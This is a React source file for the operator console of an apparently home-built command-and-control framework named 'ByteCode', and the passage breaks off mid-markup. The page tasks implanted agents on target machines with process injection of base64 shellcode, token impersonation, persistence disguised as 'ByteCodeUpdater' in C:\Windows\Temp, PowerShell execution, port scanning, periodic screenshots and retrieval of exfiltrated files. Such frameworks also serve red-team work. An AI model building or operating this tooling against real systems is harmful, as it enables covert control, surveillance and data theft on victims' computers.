import React, { useState, useEffect, useRef, useCallback, useMemo } from 'react';
import { useParams, useNavigate } from 'react-router-dom';
import { 
  Terminal as TerminalIcon, 
  Cpu, 
  Globe, 
  Clock, 
  ChevronLeft, 
  Send,
  Loader2,
  CheckCircle2,
  AlertCircle,
  FileText,
  Trash2,
  Zap,
  Folder,
  ChevronRight,
  HardDrive,
  Wifi,
  RefreshCw,
  ArrowDown,
  MousePointer2,
  Monitor,
  ShieldCheck,
  ShieldAlert,
  Bomb,
  Download,
  Activity as ActivityIcon,
  Search,
  Database,
  Upload,
  X,
} from 'lucide-react';
import { agentsApi, tasksApi, triggerBlobDownload } from '../utils/api';
import { useOperatorEvents } from '../utils/useOperatorEvents';
import { format, formatDistanceToNow } from 'date-fns';
import ConfirmDialog from '../components/ConfirmDialog';

const LiveTerminal = React.lazy(() => import('../components/LiveTerminal'));

const CollapsibleJson = ({ raw, parsed, resultId, onOpenTab, tabLabel }) => {
  const formatted = useMemo(() => JSON.stringify(parsed, null, 2), [parsed]);
  const lineCount = useMemo(() => formatted.split('\n').length, [formatted]);
  const isLarge = lineCount > 10;
  const [expanded, setExpanded] = useState(!isLarge);

  const summary = Array.isArray(parsed)
    ? `${parsed.length} items • ${lineCount} lines`
    : `${Object.keys(parsed || {}).length} keys • ${lineCount} lines`;

  return (
    <div style={{ background: 'var(--color-surface)', borderRadius: 4, border: '1px solid var(--color-border)', overflow: 'hidden' }}>
      <div style={{ padding: '4px 10px', background: 'var(--color-surface-raised)', borderBottom: expanded ? '1px solid var(--color-border-muted)' : 'none', display: 'flex', justifyContent: 'space-between', alignItems: 'center', gap: 8 }}>
        <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
          <span style={{ fontSize: 10, fontWeight: 600, color: 'var(--color-text-muted)', textTransform: 'uppercase', letterSpacing: '0.05em' }}>JSON</span>
          <span style={{ fontSize: 10.5, fontFamily: 'var(--font-mono)', color: 'var(--color-text-dim)' }}>{summary}</span>
        </div>
        <div style={{ display: 'flex', alignItems: 'center', gap: 10 }}>
          {onOpenTab && (
            <button type="button" onClick={onOpenTab}
              style={{ background: 'none', border: 'none', color: 'var(--color-primary)', fontSize: 10.5, cursor: 'pointer', fontWeight: 600 }}>
              Open {tabLabel}
            </button>
          )}
          {isLarge && (
            <button type="button" onClick={() => setExpanded(v => !v)}
              style={{ background: 'none', border: 'none', color: 'var(--color-text-muted)', fontSize: 10.5, cursor: 'pointer', fontWeight: 600 }}>
              {expanded ? 'Collapse' : 'Expand'}
            </button>
          )}
          <button type="button" onClick={() => {
            triggerBlobDownload(new Blob([raw], { type: 'application/json' }), `result_${resultId}.json`);
          }} style={{ background: 'none', border: 'none', color: 'var(--color-text-muted)', fontSize: 10.5, cursor: 'pointer', fontWeight: 600 }}>Export</button>
        </div>
      </div>
      {expanded && (
        <pre style={{ padding: '8px 10px', fontSize: 11, fontFamily: 'var(--font-mono)', color: 'var(--color-text)', margin: 0, overflowX: 'auto', maxHeight: 360, lineHeight: 1.45 }}>
          {formatted}
        </pre>
      )}
    </div>
  );
};

const AgentDetailPage = () => {
  const { id } = useParams();
  const navigate = useNavigate();
  const [data, setData] = useState(null);
  const [loading, setLoading] = useState(true);
  const [command, setCommand] = useState('');
  const [executing, setExecuting] = useState(false);
  const [activeTab, setActiveTab] = useState('console');
  const [psSearchQuery, setPsSearchQuery] = useState('');
  const [netSearchQuery, setNetSearchQuery] = useState('');
  const [fileSearchQuery, setFileSearchQuery] = useState('');
  const [psSort, setPsSort] = useState({ key: 'pid', dir: 'asc' });
  const [netSort, setNetSort] = useState({ key: 'state', dir: 'asc' });
  const [fileSort, setFileSort] = useState({ key: 'name', dir: 'asc' });
  const [openTabs, setOpenTabs] = useState(() => {
    try { return JSON.parse(localStorage.getItem('bytecode_open_tabs') || '[]'); } catch { return []; }
  });
  const [commandHistory, setCommandHistory] = useState([]);
  const [historyIndex, setHistoryIndex] = useState(-1);
  const [toasts, setToasts] = useState([]);
  const [pendingTasks, setPendingTasks] = useState([]);
  const [autoScroll, setAutoScroll] = useState(true);
  const [sidebarCollapsed, setSidebarCollapsed] = useState(false);
  const [inspectorWidth, setInspectorWidth] = useState(() => Number(localStorage.getItem('bytecode_inspector_width')) || 224);
  const [resizingInspector, setResizingInspector] = useState(false);
  const [isMonitoring, setIsMonitoring] = useState(false);
  const [screenWatch, setScreenWatch] = useState(false);
  const [screenIntervalMs, setScreenIntervalMs] = useState(5000);
  const [screenZoom, setScreenZoom] = useState('fit');
  const [localEntries, setLocalEntries] = useState([]);
  const [consoleFilter, setConsoleFilter] = useState('');
  const [confirmState, setConfirmState] = useState({ open: false, title: '', message: '', confirmLabel: 'Confirm', onConfirm: null });
  const [clearedAt, setClearedAt] = useState(() => {
    return localStorage.getItem(`bytecode_clear_${id}`) || null;
  });

  const lastResultsLength = useRef(0);
  const resultEndRef = useRef(null);
  const pendingDownloadsRef = useRef(new Map());
  const [downloadingPath, setDownloadingPath] = useState(null);

  const addToast = useCallback((title, type = 'info') => {
    const toastId = `${Date.now()}-${Math.random().toString(36).slice(2, 6)}`;
    setToasts(prev => [...prev.filter(t => t.title !== title), { id: toastId, title, type }].slice(-2));
    setTimeout(() => {
      setToasts(prev => prev.filter(t => t.id !== toastId));
    }, 2400);
  }, []);

  const fetchDetails = useCallback(async () => {
    try {
      const details = await agentsApi.get(id);
      setData(details);
      if (details?.agent?.id) {
        setOpenTabs(prev => {
          const exists = prev.some(t => t.id === details.agent.id);
          const next = exists
            ? prev.map(t => t.id === details.agent.id ? { id: details.agent.id, hostname: details.agent.hostname } : t)
            : [...prev, { id: details.agent.id, hostname: details.agent.hostname }].slice(-8);
          localStorage.setItem('bytecode_open_tabs', JSON.stringify(next));
          return next;
        });
      }
      
      setPendingTasks(prev => {
        const now = new Date();
        const results = details.results || [];
        const completed = prev.filter(pt => 
          results.some(r => String(r.task_id) === String(pt.id))
        );
        
        completed.forEach(task => {
          const result = results.find(r => String(r.task_id) === String(task.id));
          if (result && result.status !== 'success') {
            const typeStr = (task.task_type || '').replace('_json', '');
            addToast(`Task ${typeStr || 'action'} failed`, 'error');
          }
        });

        // Auto-trigger browser download for files requested from the Files tab
        for (const [dlTaskId, dlInfo] of pendingDownloadsRef.current.entries()) {
          const dlRes = results.find(r => String(r.task_id) === String(dlTaskId));
          if (!dlRes) {
            if (Date.now() - dlInfo.startedAt > 30000) {
              pendingDownloadsRef.current.delete(dlTaskId);
              setDownloadingPath(curr => (curr === dlInfo.path ? null : curr));
              addToast(`Download timed out for ${dlInfo.filename} (check if agent is online)`, 'error');
            }
            continue;
          }
          pendingDownloadsRef.current.delete(dlTaskId);
          setDownloadingPath(curr => (curr === dlInfo.path ? null : curr));

          if (dlRes.status === 'success' && dlRes.output) {
            if (dlRes.output.startsWith('FILE_EXFILTRATED:')) {
              const fullPath = dlRes.output.replace('FILE_EXFILTRATED:', '');
              const fileBasename = fullPath.split(/[\\/]/).pop();
              tasksApi.download(id, fileBasename)
                .then(async (resp) => {
                  if (!resp.ok) throw new Error(`HTTP ${resp.status}`);
                  const blob = await resp.blob();
                  triggerBlobDownload(blob, dlInfo.filename);
                })
                .catch((err) => addToast(`Download failed: ${err.message}`, 'error'));
            } else {
              triggerBlobDownload(new Blob([dlRes.output], { type: 'application/octet-stream' }), dlInfo.filename);
            }
          } else {
            addToast(dlRes.error || `Failed to download ${dlInfo.filename}`, 'error');
          }
        }

        return prev.filter(pt => {
          const isCompleted = results.some(r => String(r.task_id) === String(pt.id));
          const isStale = (now - new Date(pt.created_at)) > 30000;
          if (isStale && !isCompleted) addToast(`Task ${pt.task_type || 'unknown'} timed out`, 'error');
          return !isCompleted && !isStale;
        });
      });
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  }, [id, addToast]);

  useEffect(() => {
    let isMounted = true;
    const init = async () => { if (isMounted) await fetchDetails(); };
    init();
    const interval = setInterval(fetchDetails, 3000);
    return () => { isMounted = false; clearInterval(interval); };
  }, [fetchDetails]);

  const handleQuickAction = useCallback(async (type, payload) => {
    const targetType = type === 'ls' ? 'ls_json' : type;
    try {
      const result = await tasksApi.create(id, targetType, payload);
      const taskObj = result.task || result;
      const pushed = result.pushed;

      setPendingTasks(prev => [...prev, {
        id: taskObj.id,
        task_type: targetType,
        task_payload: JSON.stringify(payload),
        status: 'pending',
        created_at: new Date().toISOString(),
        pushed: pushed
      }]);
      fetchDetails();
      return result;
    } catch (err) {
      addToast(err.message, 'error');
    }
  }, [id, fetchDetails, addToast]);

  useEffect(() => {
    if (!isMonitoring) return;
    const monitor = setInterval(() => {
      if (activeTab === 'processes') handleQuickAction('ps_json', {});
      else if (activeTab === 'network') handleQuickAction('netstat_json', {});
    }, 5000);
    return () => clearInterval(monitor);
  }, [isMonitoring, activeTab, id, handleQuickAction]);

  useEffect(() => {
    const newLength = (data?.results?.length || 0) + pendingTasks.length;
    if (newLength > lastResultsLength.current) {
      if (autoScroll && activeTab === 'console') {
        resultEndRef.current?.scrollIntoView({ behavior: 'auto' });
      }
      lastResultsLength.current = newLength;
    }
  }, [data?.results, pendingTasks.length, autoScroll, activeTab]);

  useOperatorEvents((msg) => {
    if (msg.data?.agent_id === id || msg.data?.agentId === id) {
      fetchDetails();
    }
  });

  useEffect(() => {
    if (!resizingInspector) return;
    const onMove = (e) => {
      const containerLeft = document.querySelector('.main-panel')?.getBoundingClientRect().left || 0;
      const next = Math.min(380, Math.max(180, Math.round(e.clientX - containerLeft)));
      setInspectorWidth(next);
      localStorage.setItem('bytecode_inspector_width', String(next));
    };
    const onUp = () => setResizingInspector(false);
    window.addEventListener('mousemove', onMove);
    window.addEventListener('mouseup', onUp);
    return () => {
      window.removeEventListener('mousemove', onMove);
      window.removeEventListener('mouseup', onUp);
    };
  }, [resizingInspector]);

  useEffect(() => {
    if (!screenWatch || activeTab !== 'screen') return;
    const timer = setInterval(() => {
      handleQuickAction('screenshot', {});
    }, screenIntervalMs);
    return () => clearInterval(timer);
  }, [screenWatch, screenIntervalMs, activeTab, handleQuickAction]);

  useEffect(() => {
    const tabOrder = ['console', 'pty', 'processes', 'network', 'files', 'screen', 'bof'];
    const onKeyDown = (e) => {
      if (!(e.ctrlKey || e.metaKey)) return;
      const key = e.key.toLowerCase();
      if (key === 'b') {
        e.preventDefault();
        setSidebarCollapsed((v) => !v);
      } else if (key === 'l') {
        e.preventDefault();
        const now = new Date().toISOString();
        localStorage.setItem(`bytecode_clear_${id}`, now);
        setClearedAt(now);
      } else if (['1', '2', '3', '4', '5', '6', '7'].includes(key)) {
        e.preventDefault();
        setActiveTab(tabOrder[Number(key) - 1]);
      }
    };
    window.addEventListener('keydown', onKeyDown);
    return () => window.removeEventListener('keydown', onKeyDown);
  }, [id]);

  const handleKillAgent = () => {
    setConfirmState({
      open: true,
      title: 'Terminate Endpoint',
      message: `Terminate ${data?.agent?.hostname || 'this agent'}? It will stop responding to beacons.`,
      confirmLabel: 'Terminate',
      onConfirm: async () => {
        setConfirmState((s) => ({ ...s, open: false }));
        try {
          await agentsApi.kill(id);
          navigate('/agents');
        } catch (err) {
          addToast(err.message, 'error');
        }
      },
    });
  };

  const handleCommand = async (e) => {
    e.preventDefault();
    if (!command.trim() || executing) return;

    const parts = command.trim().split(/\s+/);
    const cmd = parts[0].toLowerCase();
    const args = parts.slice(1);

    let taskType = 'execute_command';
    let payload = { command };

    switch (cmd) {
      case 'clear': {
        const sortedResults = [...(data?.results || [])].sort((a, b) => new Date(a.created_at) - new Date(b.created_at));
        const allItems = [...sortedResults, ...pendingTasks].sort((a, b) => new Date(a.created_at) - new Date(b.created_at));
        const latestItem = allItems[allItems.length - 1];
        const clearPoint = latestItem ? latestItem.created_at : new Date().toISOString();
        setClearedAt(clearPoint);
        localStorage.setItem(`bytecode_clear_${id}`, clearPoint);
        setCommand('');
        return;
      }
      case 'getprivs': taskType = 'getprivs'; payload = {}; break;
      case 'impersonate':
        if (args.length < 1) return addToast('Usage: impersonate <pid>', 'error');
        taskType = 'impersonate'; payload = { pid: parseInt(args[0]) }; break;
      case 'revert_self': taskType = 'revert_self'; payload = {}; break;
      case 'ps': taskType = 'ps_json'; payload = {}; break;
      case 'ls': taskType = 'ls_json'; payload = { path: args[0] || '.' }; break;
      case 'screenshot': taskType = 'screenshot'; payload = {}; break;
      case 'self_destruct':
        if (!confirm('Are you sure? This will remove the agent from the target.')) return;
        taskType = 'self_destruct'; payload = {}; break;
      case 'netstat': taskType = 'netstat_json'; payload = {}; break;
      case 'portscan':
        if (args.length < 1) return addToast('Usage: portscan <target> [ports]', 'error');
        taskType = 'portscan'; payload = { target: args[0], ports: args[1] || '1-1024' }; break;
      case 'persist':
        taskType = 'persist'; payload = { name: args[0] || 'ByteCodeUpdater', path: args[1] || 'C:\\Windows\\Temp\\bytecode.exe' }; break;
      case 'unpersist': taskType = 'unpersist'; payload = { name: args[0] || 'ByteCodeUpdater' }; break;
      case 'getenv': taskType = 'getenv'; payload = {}; break;
      case 'powershell':
        if (args.length < 1) return addToast('Usage: powershell <script_block>', 'error');
        taskType = 'powershell'; payload = { command: args.join(' ') }; break;
      case 'inject':
        if (args.length < 2) return addToast('Usage: inject <pid> <base64_shellcode>', 'error');
        taskType = 'inject'; payload = { pid: parseInt(args[0]), shellcode: args[1] }; break;
      case 'mkdir': if (args.length < 1) return addToast('Usage: mkdir <path>', 'error'); taskType = 'mkdir'; payload = { path: args[0] }; break;
      case 'rm': if (args.length < 1) return addToast('Usage: rm <path>', 'error'); taskType = 'rm'; payload = { path: args[0] }; break;
      case 'cp': if (args.length < 2) return addToast('Usage: cp <src> <dest>', 'error'); taskType = 'cp'; payload = { src: args[0], dest: args[1] }; break;
      case 'mv': if (args.length < 2) return addToast('Usage: mv <src> <dest>', 'error'); taskType = 'mv'; payload = { src: args[0], dest: args[1] }; break;
      case 'cat': if (args.length < 1) return addToast('Usage: cat <path>', 'error'); taskType = 'cat'; payload = { path: args[0] }; break;
      case 'help':
        setLocalEntries(prev => [...prev, {
          id: `local-${Date.now()}`,
          task_type: 'help',
          task_payload: JSON.stringify({ command: 'help' }),
          status: 'success',
          created_at: new Date().toISOString(),
          output: [
            'Built-in Commands:',
            '  ps | ls [path] | cd <path> | pwd | cat <path> | download <path>',
            '  mkdir <path> | rm <path> | cp <src> <dest> | mv <src> <dest>',
            '  netstat | portscan <target> [ports] | screenshot | getenv',
            '  getprivs | impersonate <pid> | revert_self | persist | unpersist',
            '  powershell <script> | inject <pid> <b64> | self_destruct',
          ].join('\n'),
        }]);
        setCommand('');
        return;
    }

    setExecuting(true);
    try {
      const result = await tasksApi.create(id, taskType, payload);
      const taskObj = result.task || result;
      setPendingTasks(prev => [...prev, {
        id: taskObj.id,
        task_type: taskType,
        task_payload: JSON.stringify(payload),
        status: 'pending',
        created_at: new Date().toISOString()
      }]);
      setCommandHistory(prev => [command, ...prev].slice(0, 50));
      setHistoryIndex(-1);
      setCommand('');
      fetchDetails();
    } catch (err) {
      console.error(err);
      addToast('Failed to dispatch task', 'error');
    } finally {
      setExecuting(false);
    }
  };

  const handleKeyDown = (e) => {
    if (e.key === 'ArrowUp') {
      e.preventDefault();
      if (historyIndex < commandHistory.length - 1) {
        const nextIndex = historyIndex + 1;
        setHistoryIndex(nextIndex);
        setCommand(commandHistory[nextIndex]);
      }
    } else if (e.key === 'Tab') {
      const trimmed = command.trimStart();
      if (!trimmed.includes(' ') && trimmed.length > 0) {
        const builtins = [
          'getprivs', 'impersonate', 'revert_self', 'ps', 'ls', 'cd', 'pwd',
          'screenshot', 'netstat', 'portscan', 'persist', 'unpersist', 'getenv',
          'powershell', 'inject', 'mkdir', 'rm', 'cp', 'mv', 'cat', 'download',
          'self_destruct', 'help',
        ];
        const match = builtins.find(cmd => cmd.startsWith(trimmed.toLowerCase()));
        if (match) {
          e.preventDefault();
          setCommand(match + ' ');
        }
      }
    } else if (e.key === 'ArrowDown') {
      e.preventDefault();
      if (historyIndex > -1) {
        const nextIndex = historyIndex - 1;
        setHistoryIndex(nextIndex);
        setCommand(nextIndex === -1 ? '' : commandHistory[nextIndex]);
      }
    }
  };

  const renderOutput = (res) => {
    if (res.output && res.output.startsWith('SCREENSHOT:')) {
      const dataUri = res.output.replace('SCREENSHOT:', '');
      return (
        <div style={{ display: 'flex', flexDirection: 'column', gap: 6 }}>
          <span style={{ fontSize: 11, color: 'var(--color-text-muted)' }}>Screenshot captured</span>
          <img src={dataUri} alt="Screenshot" style={{ borderRadius: 8, border: '1px solid var(--color-border)', maxWidth: '100%', cursor: 'zoom-in' }} onClick={() => window.open(dataUri)} />
        </div>
      );
    }

    if (res.output && res.output.startsWith('FILE_EXFILTRATED:')) {
      const fullPath = res.output.replace('FILE_EXFILTRATED:', '');
      const fileBasename = fullPath.split(/[\\/]/).pop();
      const filename = fileBasename.split('_').slice(1).join('_') || fileBasename;
      return (
        <div style={{ padding: 14, borderRadius: 8, background: 'var(--color-surface-raised)', border: '1px solid var(--color-border)', display: 'flex', alignItems: 'center', justifyContent: 'space-between' }}>
          <div style={{ display: 'flex', alignItems: 'center', gap: 10 }}>
            <Download size={18} style={{ color: 'var(--color-primary)' }} />
            <div>
              <div style={{ fontSize: 10, fontWeight: 600, color: 'var(--color-primary)', textTransform: 'uppercase' }}>File Captured</div>
              <div style={{ fontSize: 12, fontWeight: 600, color: 'var(--color-text-header)' }}>{filename}</div>
            </div>
          </div>
          <button onClick={async () => {
            try {
              const response = await tasksApi.download(id, fileBasename);
              if (!response.ok) throw new Error('Download failed');
              const blob = await response.blob();
              triggerBlobDownload(blob, filename);
            } catch (err) { addToast(err.message, 'error'); }
          }} className="btn btn-primary" style={{ fontSize: 11 }}>Download File</button>
        </div>
      );
    }

    const isBinaryOrDownload = res.task_type === 'download' || 
      (res.output && (res.output.startsWith('PK\x03\x04') || res.output.startsWith('PK\x05\x06') || res.output.startsWith('%PDF') || res.output.startsWith('\x7fELF') || res.output.startsWith('MZ')));

    if (isBinaryOrDownload) {
      let payloadObj = {};
      try { payloadObj = typeof res.task_payload === 'string' ? JSON.parse(res.task_payload) : (res.task_payload || {}); } catch { /* ignore invalid JSON */ }
      const targetPath = payloadObj.path || 'exfiltrated_file';
      const filename = targetPath.split(/[\\/]/).pop() || 'file.bin';

      return (
        <div style={{ padding: 14, borderRadius: 8, background: 'var(--color-surface-raised)', border: '1px solid var(--color-border)', display: 'flex', alignItems: 'center', justifyContent: 'space-between' }}>
          <div style={{ display: 'flex', alignItems: 'center', gap: 10 }}>
            <Download size={18} style={{ color: 'var(--color-primary)' }} />
            <div>
              <div style={{ fontSize: 10, fontWeight: 600, color: 'var(--color-primary)', textTransform: 'uppercase' }}>File Captured</div>
              <div style={{ fontSize: 12, fontWeight: 600, color: 'var(--color-text-header)' }}>{filename}</div>
              <div style={{ fontSize: 10, color: 'var(--color-text-dim)', fontFamily: 'var(--font-mono)' }}>{targetPath}</div>
            </div>
          </div>
          <button onClick={() => {
            triggerBlobDownload(new Blob([res.output], { type: 'application/octet-stream' }), filename);
          }} className="btn btn-primary" style={{ fontSize: 11 }}>Download File</button>
        </div>
      );
    }

    if (res.output && (res.output.trim().startsWith('{') || res.output.trim().startsWith('['))) {
      try {
        const parsed = JSON.parse(res.output);
        const tabMap = { ps_json: ['processes', 'Processes'], netstat_json: ['network', 'Network'], ls_json: ['files', 'Files'] };
        const mapped = tabMap[res.task_type];
        return (
          <CollapsibleJson
            raw={res.output}
            parsed={parsed}
            resultId={res.id}
            onOpenTab={mapped ? () => setActiveTab(mapped[0]) : undefined}
            tabLabel={mapped ? mapped[1] : undefined}
          />
        );
      } catch { /* ignore invalid JSON */ }
    }

    return (
      <pre style={{ margin: 0, padding: '8px 10px', borderRadius: 4, background: 'var(--color-surface)', border: '1px solid var(--color-border)', fontFamily: 'var(--font-mono)', fontSize: 11.5, color: 'var(--color-text)', whiteSpace: 'pre-wrap', lineHeight: 1.45 }}>
        {res.output || (res.error ? `ERROR: ${res.error}` : 'No output')}
      </pre>
    );
  };

  const agent = data?.agent;
  const results = useMemo(() => data?.results || [], [data?.results]);
  const isOnline = agent && agent.connection_status === 'online';

  const psList = useMemo(() => {
    const res = [...results].reverse().find(r => r.task_type === 'ps_json' && r.status === 'success');
    try { const parsed = res ? JSON.parse(res.output) : null; return Array.isArray(parsed) ? parsed : null; }
    catch { return null; }
  }, [results]);

  const netList = useMemo(() => {
    const res = [...results].reverse().find(r => r.task_type === 'netstat_json' && r.status === 'success');
    try { const parsed = res ? JSON.parse(res.output) : null; return Array.isArray(parsed) ? parsed : null; }
    catch { return null; }
  }, [results]);

  const latestScreenshot = useMemo(() => {
    const res = [...results].reverse().find(r => r.output && r.output.startsWith('SCREENSHOT:'));
    if (!res) return null;
    return {
      dataUri: res.output.replace('SCREENSHOT:', ''),
      createdAt: res.created_at,
      id: res.id,
    };
  }, [results]);

  const getLatestLsResult = () => {
    const lsRes = [...results].reverse().find(r => r.task_type === 'ls_json' && r.status === 'success');
    if (!lsRes) return null;
    try {
      const parsed = JSON.parse(lsRes.output);
      if (!parsed || !Array.isArray(parsed.files)) return null;
      return parsed;
    } catch { return null; }
  };

  const joinPath = (base, addition) => {
    if (!base || base === '.') return addition;
    const isWindows = base.includes('\\') || (agent?.os === 'windows');
    const separator = isWindows ? '\\' : '/';
    let cleanBase = base.endsWith(separator) ? base.slice(0, -1) : base;
    return `${cleanBase}${separator}${addition}`;
  };

  if (!data || !agent) {
    return (
      <div style={{ flex: 1, display: 'flex', alignItems: 'center', justifyContent: 'center', background: 'var(--color-background)' }}>
        {loading ? (
          <div style={{ display: 'flex', flexDirection: 'column', alignItems: 'center', gap: 12 }}>
            <Loader2 size={24} style={{ color: 'var(--color-primary)', animation: 'spin 1s linear infinite' }} />
            <p style={{ fontSize: 11, fontWeight: 600, color: 'var(--color-text-dim)', textTransform: 'uppercase', letterSpacing: '0.1em' }}>Connecting...</p>
          </div>
        ) : (
          <div style={{ display: 'flex', flexDirection: 'column', alignItems: 'center', gap: 16, padding: 40, borderRadius: 14, background: 'var(--color-surface)', border: '1px solid var(--color-border)' }}>
            <AlertCircle size={32} style={{ color: 'var(--color-error)' }} />
            <div style={{ textAlign: 'center' }}>
              <h3 style={{ fontSize: 14, fontWeight: 600, color: 'var(--color-text-header)', marginBottom: 4 }}>Endpoint Unavailable</h3>
              <p style={{ fontSize: 12, color: 'var(--color-text-muted)' }}>Could not load data for this agent.</p>
            </div>
            <button onClick={() => navigate('/agents')} className="btn btn-secondary">Back to Endpoints</button>
          </div>
        )}
      </div>
    );
  }

  const sortItems = (list, sortCfg) => {
    const dir = sortCfg.dir === 'asc' ? 1 : -1;
    return [...list].sort((a, b) => {
      const av = a[sortCfg.key];
      const bv = b[sortCfg.key];
      if (typeof av === 'number' && typeof bv === 'number') return (av - bv) * dir;
      return String(av ?? '').localeCompare(String(bv ?? ''), undefined, { numeric: true }) * dir;
    });
  };

  const toggleSort = (setter, key) => {
    setter(prev => ({ key, dir: prev.key === key && prev.dir === 'asc' ? 'desc' : 'asc' }));
  };

  const sortArrow = (sortCfg, key) => (sortCfg.key === key ? (sortCfg.dir === 'asc' ? ' ▲' : ' ▼') : '');

  return (
    <div style={{ flex: 1, display: 'flex', flexDirection: 'column', overflow: 'hidden', minHeight: 0, background: 'var(--color-background)' }}>
      {/* ── Multi-Agent Open Tabs ── */}
      {openTabs.length > 0 && (
        <div style={{ height: 28, flexShrink: 0, display: 'flex', alignItems: 'center', background: '#090c10', borderBottom: '1px solid var(--color-border-muted)', padding: '0 8px', gap: 4, overflowX: 'auto' }}>
          {openTabs.map(tab => {
            const isCurrent = tab.id === id;
            return (
              <div key={tab.id}
                onClick={() => !isCurrent && navigate(`/agents/${tab.id}`)}
                style={{
                  display: 'inline-flex', alignItems: 'center', gap: 6, height: 22, padding: '0 8px', borderRadius: 3, cursor: 'pointer',
                  background: isCurrent ? 'var(--color-surface-raised)' : 'transparent',
                  border: isCurrent ? '1px solid var(--color-border)' : '1px solid transparent',
                  color: isCurrent ? 'var(--color-text-header)' : 'var(--color-text-muted)',
                  fontSize: 11, fontWeight: isCurrent ? 600 : 500, whiteSpace: 'nowrap',
                }}>
                <Monitor size={11} style={{ color: isCurrent ? 'var(--color-primary)' : 'inherit' }} />
                <span>{tab.hostname || tab.id.slice(0, 8)}</span>
                {openTabs.length > 1 && (
                  <button
                    type="button"
                    onClick={(e) => {
                      e.stopPropagation();
                      const next = openTabs.filter(t => t.id !== tab.id);
                      setOpenTabs(next);
                      localStorage.setItem('bytecode_open_tabs', JSON.stringify(next));
                      if (isCurrent && next.length > 0) navigate(`/agents/${next[next.length - 1].id}`);
                    }}
                    style={{ background: 'none', border: 'none', color: 'var(--color-text-dim)', cursor: 'pointer', display: 'flex', padding: 0 }}
                    title="Close tab"
                  >
                    <X size={11} />
                  </button>
                )}
              </div>
            );
          })}
        </div>
      )}

      {/* ── Top Header Strip ── */}
      <div className="topbar">
        <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
          <button onClick={() => navigate('/agents')} className="btn btn-secondary" style={{ padding: '4px 8px' }}>
            <ChevronLeft size={13} /> Back
          </button>
          <button onClick={() => setSidebarCollapsed(!sidebarCollapsed)} className="btn btn-secondary" style={{ padding: '4px 7px' }} title="Toggle inspector">
            <ActivityIcon size={13} />
          </button>
        </div>

        <div style={{ display: 'flex', alignItems: 'center', gap: 8, flex: 1, minWidth: 0 }}>
          <div className={`agent-dot ${isOnline ? 'online' : ''}`} />
          <span style={{ fontSize: 12.5, fontWeight: 600, color: 'var(--color-text-header)', letterSpacing: '-0.01em' }}>{agent.hostname}</span>
          <span
            onClick={() => { navigator.clipboard?.writeText(agent.id); addToast('Agent ID copied', 'info'); }}
            title={`Click to copy full ID: ${agent.id}`}
            style={{ fontSize: 11, fontFamily: 'var(--font-mono)', color: 'var(--color-text-muted)', cursor: 'pointer', padding: '1px 6px', borderRadius: 3, background: 'var(--color-surface-raised)', border: '1px solid var(--color-border-muted)' }}
          >
            {agent.id.slice(0, 8)}
          </span>
        </div>

        <div style={{ display: 'flex', alignItems: 'center', gap: 12 }}>
          <div style={{ display: 'flex', alignItems: 'center', gap: 5, fontSize: 11, color: 'var(--color-text-muted)', fontVariantNumeric: 'tabular-nums' }}>
            <span>Seen</span>
            <span style={{ fontWeight: 600, color: 'var(--color-text)' }}>{agent.last_seen ? formatDistanceToNow(new Date(agent.last_seen), { addSuffix: true }) : 'Never'}</span>
          </div>
          <button onClick={handleKillAgent} className="btn btn-danger" style={{ padding: '4px 9px', fontSize: 11 }}>
            <Trash2 size={12} /> Terminate
          </button>
        </div>
      </div>

      {/* ── Main Layout ── */}
      <div style={{ flex: 1, display: 'flex', overflow: 'hidden', minHeight: 0 }}>
        {/* Left Inspector */}
        {!sidebarCollapsed && (
          <>
            <div style={{ width: inspectorWidth, flexShrink: 0, background: 'var(--color-surface)', overflowY: 'auto', display: 'flex', flexDirection: 'column' }}>
            {/* Specs */}
            <div style={{ padding: '10px 12px', borderBottom: '1px solid var(--color-border-muted)' }}>
              <div style={{ fontSize: 10, fontWeight: 600, color: 'var(--color-text-muted)', textTransform: 'uppercase', letterSpacing: '0.06em', marginBottom: 6 }}>Endpoint</div>
              <div style={{ display: 'flex', flexDirection: 'column' }}>
                {[
                  { label: 'OS', value: agent.os, icon: Monitor },
                  { label: 'Arch', value: agent.arch, icon: Cpu },
                  { label: 'PID', value: agent.pid, icon: ActivityIcon },
                  { label: 'IP', value: agent.external_ip || agent.internal_ip || '0.0.0.0', icon: Wifi },
                ].map((item, i) => (
                  <div key={i} style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', height: 24, borderBottom: i < 3 ? '1px solid var(--color-border-muted)' : 'none' }}>
                    <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
                      <item.icon size={11} style={{ color: 'var(--color-text-dim)' }} />
                      <span style={{ fontSize: 11, color: 'var(--color-text-muted)' }}>{item.label}</span>
                    </div>
                    <span style={{ fontSize: 11, fontFamily: 'var(--font-mono)', fontWeight: 500, color: 'var(--color-text-header)' }}>{item.value}</span>
                  </div>
                ))}
              </div>
            </div>

            {/* Quick Commands */}
            <div style={{ padding: '10px 12px', borderBottom: '1px solid var(--color-border-muted)' }}>
              <div style={{ fontSize: 10, fontWeight: 600, color: 'var(--color-text-muted)', textTransform: 'uppercase', letterSpacing: '0.06em', marginBottom: 6 }}>Actions</div>
              <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: 4 }}>
                {[
                  { label: 'Processes', icon: Cpu, type: 'ps_json' },
                  { label: 'Network', icon: Wifi, type: 'netstat_json' },
                  { label: 'Files', icon: Folder, type: 'ls_json' },
                  { label: 'Screen', icon: Monitor, type: 'screenshot' },
                  { label: 'Privs', icon: ShieldCheck, type: 'getprivs' },
                  { label: 'Revert', icon: MousePointer2, type: 'revert_self' },
                ].map((action, i) => (
                  <button key={i} onClick={() => handleQuickAction(action.type, {})}
                    className="btn btn-secondary" style={{ padding: '5px 7px', justifyContent: 'flex-start', gap: 6, fontSize: 11, fontWeight: 500 }}>
                    <action.icon size={12} style={{ color: 'var(--color-primary)', flexShrink: 0 }} />
                    <span>{action.label}</span>
                  </button>
                ))}
              </div>
            </div>

            {/* Danger Actions */}
            <div style={{ padding: '10px 12px', borderBottom: '1px solid var(--color-border-muted)' }}>
              <div style={{ fontSize: 10, fontWeight: 600, color: 'var(--color-text-muted)', textTransform: 'uppercase', letterSpacing: '0.06em', marginBottom: 6 }}>Lifecycle</div>
              <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: 4 }}>
